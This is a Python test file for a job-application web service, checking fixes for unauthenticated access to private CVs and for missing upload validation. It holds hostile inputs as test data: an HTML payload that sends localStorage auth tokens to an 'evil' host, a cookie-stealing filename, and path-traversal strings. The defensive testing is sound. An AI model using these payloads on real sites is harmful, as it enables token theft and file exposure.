# -*- coding: utf-8 -*-
"""Guards for SEC-1 (private files served unauthenticated) and SEC-2 (no
upload validation).

Every test here pins a defect that was live in production, measured against the
running instance. Per the testing conventions in CLAUDE.md the names describe
the *wrong* behaviour, so a failure says what broke rather than what function
stopped working.

The shipped defect, for the record: ``app.mount("/uploads", StaticFiles(...))``
made every user's CV downloadable with no token. A real document came back over
HTTP with no ``Authorization`` header::

    $ curl -s -o /dev/null -w "%{http_code} %{size_download}" \\
        http://localhost:8010/uploads/1/resume/db55808a-….docx
    200  233924

Combined with the absence of any extension check, that was a full stored-XSS
chain into the bearer token in ``localStorage``.
"""

import io
import os

import pytest

from app.services import upload_validation
from app.services.upload_validation import UploadRejected, validate_upload

PDF = b"%PDF-1.7\n" + b"x" * 200
PNG = b"\x89PNG\r\n\x1a\n" + b"x" * 200
JPEG = b"\xff\xd8\xff\xe0" + b"x" * 200
DOCX = b"PK\x03\x04" + b"x" * 200
HTML = b"<html><script>fetch('//evil/'+localStorage.authToken)</script></html>"


# ── SEC-1: the static mount ─────────────────────────────────────────────────

def test_uploads_are_not_mounted_as_static_files():
    """`/uploads` served private CVs to anyone who could reach the port.

    Production symptom: an unauthenticated GET returned a 233 KB .docx. This
    asserts on the app's own route table so the line cannot be reinstated
    without a red test, whatever it is named.
    """
    from app.main import app

    static_mounts = [
        r for r in app.routes
        if r.__class__.__name__ == "Mount" and str(getattr(r, "path", "")).startswith("/uploads")
    ]
    assert not static_mounts, (
        "uploads/ is mounted as StaticFiles again — that serves every user's "
        "CV and photo with no authentication. Serve them through "
        "GET /documents/{id}/file instead."
    )


@pytest.fixture
def anon_client(db):
    """A client with **no** authenticated user.

    The shared `client` fixture overrides `get_current_user`, which is right for
    every other test and useless for this one — it would make an anonymous
    request look authenticated and the test would pass for the wrong reason.
    """
    from starlette.testclient import TestClient
    import app.main as main_module

    def override_get_db():
        yield db

    main_module.app.dependency_overrides[main_module.get_db] = override_get_db
    with TestClient(main_module.app, raise_server_exceptions=False) as c:
        yield c
    main_module.app.dependency_overrides.clear()


def test_unauthenticated_request_for_a_stored_file_is_refused(anon_client):
    """No token must mean no bytes, on both the canonical and legacy paths."""
    for path in ("/documents/1/file", "/uploads/1/resume/anything.docx"):
        res = anon_client.get(path)
        assert res.status_code in (401, 403), (
            f"{path} returned {res.status_code} without a token — private "
            f"files must never be readable anonymously"
        )


def test_another_users_document_is_not_downloadable(client, auth_headers, db, test_user):
    """Ownership is enforced in the query, so a foreign id is a 404."""
    from app.models.database import User, UserDocument
    from app.services.auth import get_password_hash

    other = User(
        email="someone.else@example.com",
        password_hash=get_password_hash("x"),
        full_name="Other Person",
    )
    db.add(other)
    db.commit()
    doc = UserDocument(
        user_id=other.id,
        document_type="resume",
        original_filename="their_cv.pdf",
        stored_filename="aaaaaaaa-0000.pdf",
        file_path=os.path.join("uploads", str(other.id), "resume", "aaaaaaaa-0000.pdf"),
        file_size=10,
        mime_type="application/pdf",
    )
    db.add(doc)
    db.commit()

    assert client.get(f"/documents/{doc.id}/file", headers=auth_headers).status_code == 404
    assert client.get(
        f"/uploads/{other.id}/resume/{doc.stored_filename}", headers=auth_headers
    ).status_code == 404


def test_served_content_type_does_not_come_from_the_upload():
    """`mime_type` is attacker-supplied; echoing it back re-opens the XSS.

    The stored filename decides the type, and the table has no entry that can
    produce active content.
    """
    assert upload_validation.content_type_for("x.png") == "image/png"
    assert upload_validation.content_type_for("x.unknown") == "application/octet-stream"
    for ext, kind in upload_validation.ALLOWED.items():
        base = kind.content_type.split(";")[0].strip()
        assert base not in upload_validation.FORBIDDEN_CONTENT_TYPES, (
            f"{ext} would be served as {base}, which can execute script in our origin"
        )


def test_only_inert_types_may_render_in_place():
    """Anything that could run script must download, not render."""
    assert upload_validation.is_inline_safe("a.pdf")
    assert upload_validation.is_inline_safe("a.png")
    assert not upload_validation.is_inline_safe("a.docx")
    assert not upload_validation.is_inline_safe("a.txt")
    assert not upload_validation.is_inline_safe("a.html")


# ── SEC-2: upload validation ────────────────────────────────────────────────

def test_an_html_file_is_not_accepted_as_a_document():
    """The payload half of the XSS chain. Upload x.html, get stored XSS."""
    with pytest.raises(UploadRejected) as exc:
        validate_upload(filename="payload.html", content=HTML)
    assert ".html" in str(exc.value)


@pytest.mark.parametrize("name", ["x.svg", "x.exe", "x.js", "x.phtml", "x.htm", "x"])
def test_dangerous_and_unknown_extensions_are_refused(name):
    with pytest.raises(UploadRejected):
        validate_upload(filename=name, content=b"anything at all")


def test_a_renamed_payload_is_caught_by_its_content():
    """An extension is a claim; the first bytes are the evidence.

    Without this, `payload.pdf` containing HTML would be stored and then served
    as `application/pdf` — and a browser that sniffs would still run it.
    """
    with pytest.raises(UploadRejected) as exc:
        validate_upload(filename="payload.pdf", content=HTML)
    assert "does not contain" in str(exc.value)


def test_a_binary_payload_renamed_to_txt_is_refused():
    with pytest.raises(UploadRejected):
        validate_upload(filename="payload.txt", content=b"MZ\x00\x90\x00\x03")


@pytest.mark.parametrize("name,content", [
    ("cv.pdf", PDF), ("cv.docx", DOCX), ("photo.png", PNG),
    ("photo.jpg", JPEG), ("notes.txt", b"hello, plain text"),
])
def test_genuine_documents_are_still_accepted(name, content):
    """A gate that blocks everything protects nothing (§0.9 calibration)."""
    result = validate_upload(filename=name, content=content)
    assert result.extension == os.path.splitext(name)[1]
    assert result.size == len(content)


def test_oversize_upload_is_refused():
    """`max_upload_size_mb` existed in config and was never read (ENG-1)."""
    cap = upload_validation.max_upload_bytes()
    with pytest.raises(UploadRejected) as exc:
        validate_upload(filename="big.pdf", content=PDF[:9] + b"x" * cap)
    assert "exceeds" in str(exc.value)


def test_empty_upload_is_refused():
    with pytest.raises(UploadRejected):
        validate_upload(filename="empty.pdf", content=b"")


def test_a_profile_picture_must_be_an_image():
    with pytest.raises(UploadRejected):
        validate_upload(filename="cv.pdf", content=PDF, document_type="profile_picture")
    assert validate_upload(
        filename="me.png", content=PNG, document_type="profile_picture"
    ).extension == ".png"


# ── SEC-2: the filename is rendered as markup ───────────────────────────────

def test_a_filename_cannot_carry_markup():
    """`original_filename` is interpolated into innerHTML in the Documents tab.

    Sanitising on the way in means every current and future reader is safe
    without having to find them all.
    """
    cleaned = upload_validation.safe_display_filename(
        '<img src=x onerror="alert(document.cookie)">.pdf'
    )
    for ch in "<>\"'":
        assert ch not in cleaned
    assert cleaned.endswith(".pdf")


def test_a_filename_cannot_carry_a_path():
    """Directory components must not survive to the stored or displayed name."""
    for raw in ("../../../../etc/passwd.txt", r"C:\Windows\System32\drivers.txt",
                "subdir/report.pdf"):
        cleaned = upload_validation.safe_display_filename(raw)
        assert "/" not in cleaned and "\\" not in cleaned and ".." not in cleaned


def test_a_display_filename_is_never_empty():
    """An empty name would render as a blank, unclickable row."""
    for raw in ("", None, "...", "<<<>>>"):
        assert upload_validation.safe_display_filename(raw)


def test_save_document_refuses_a_dangerous_extension_outside_http(db, test_user):
    """`save_document` is reachable from scripts, not only from the endpoint.

    A stored `.html` is a live payload however it arrived, so the storage layer
    carries the same guard (§0.3: leave the guard behind).
    """
    from app.models.schemas import DocumentCreate, DocumentType
    from app.services.documents import DocumentService

    svc = DocumentService(upload_base_path="uploads")
    with pytest.raises(ValueError):
        svc.save_document(
            db=db,
            user_id=test_user.id,
            document_data=DocumentCreate(
                document_type=DocumentType.OTHER, original_filename="payload.html"
            ),
            file_content=HTML,
            original_filename="payload.html",
        )


# ── SEC-2: the endpoint, end to end ─────────────────────────────────────────

def test_upload_endpoint_rejects_an_html_payload(client, auth_headers):
    res = client.post(
        "/documents/upload",
        data={"document_type": "other"},
        files={"file": ("payload.html", io.BytesIO(HTML), "text/html")},
        headers=auth_headers,
    )
    assert res.status_code == 400, (
        f"the endpoint accepted an HTML upload ({res.status_code}) — that is the "
        f"stored-XSS payload this gate exists to stop"
    )


def test_upload_endpoint_still_accepts_a_real_pdf(client, auth_headers):
    res = client.post(
        "/documents/upload",
        data={"document_type": "resume"},
        files={"file": ("my cv.pdf", io.BytesIO(PDF), "application/pdf")},
        headers=auth_headers,
    )
    assert res.status_code == 201, res.text
    assert res.json()["original_filename"] == "my cv.pdf"


def test_batch_upload_is_not_a_way_around_validation(client, auth_headers):
    res = client.post(
        "/documents/upload-multiple",
        files=[
            ("files", ("ok.pdf", io.BytesIO(PDF), "application/pdf")),
            ("files", ("payload.html", io.BytesIO(HTML), "text/html")),
        ],
        headers=auth_headers,
    )
    assert res.status_code == 201, res.text
    body = res.json()
    assert body["uploaded_count"] == 1
    assert body["failed_count"] == 1
    # The failure must name the reason, not just report a count (§0.2 rule 7).
    assert ".html" in body["failed_uploads"][0]["error"]


# ── SEC-1: generated application materials ─────────────────────────────────
#
# The larger half of the exposure by count. 319 tailored CVs and cover letters
# sat under `uploads/<user>/applications/<id>/` with date-stamped, guessable
# names and were served by the same mount. A tailored CV names the employer the
# user is applying to, so it is *more* sensitive than the original.

def test_application_materials_are_not_readable_anonymously(anon_client):
    for which in ("cv", "cover_letter"):
        res = anon_client.get(f"/applications/1/materials/{which}")
        assert res.status_code in (401, 403), (
            f"materials/{which} returned {res.status_code} with no token"
        )


def test_another_users_application_materials_are_not_downloadable(client, auth_headers, db):
    from app.models.database import JobApplication, User
    from app.services.auth import get_password_hash

    other = User(
        email="rival@example.com",
        password_hash=get_password_hash("x"),
        full_name="Rival Candidate",
    )
    db.add(other)
    db.commit()
    app_row = JobApplication(
        user_id=other.id,
        status="prepared",
        cv_path=os.path.join("uploads", str(other.id), "applications", "1", "CV.pdf"),
        cl_path=os.path.join("uploads", str(other.id), "applications", "1", "CL.pdf"),
    )
    db.add(app_row)
    db.commit()

    for which in ("cv", "cover_letter"):
        res = client.get(f"/applications/{app_row.id}/materials/{which}", headers=auth_headers)
        assert res.status_code == 404, (
            f"another user's generated {which} was reachable ({res.status_code})"
        )


def test_material_name_selects_a_column_not_a_path(client, auth_headers):
    """`which` must never be usable to address a file.

    A path-shaped value has to be refused by the allowlist, not resolved.
    """
    for which in ("../../career_revolution.db", "..%2F..%2Fsecrets", "env"):
        res = client.get(f"/applications/1/materials/{which}", headers=auth_headers)
        # 422 when the router rejects the shape, 400 from the allowlist —
        # either way no file is served.
        assert res.status_code in (400, 404, 422), res.status_code


def test_missing_materials_say_what_to_do(client, auth_headers, db, test_user):
    """An empty state must diagnose itself (§0.2 rule 7), not 404 blankly."""
    from app.models.database import JobApplication

    app_row = JobApplication(user_id=test_user.id, status="draft")
    db.add(app_row)
    db.commit()
    res = client.get(f"/applications/{app_row.id}/materials/cv", headers=auth_headers)
    assert res.status_code == 404
    assert "Prepare Materials" in res.json()["detail"]
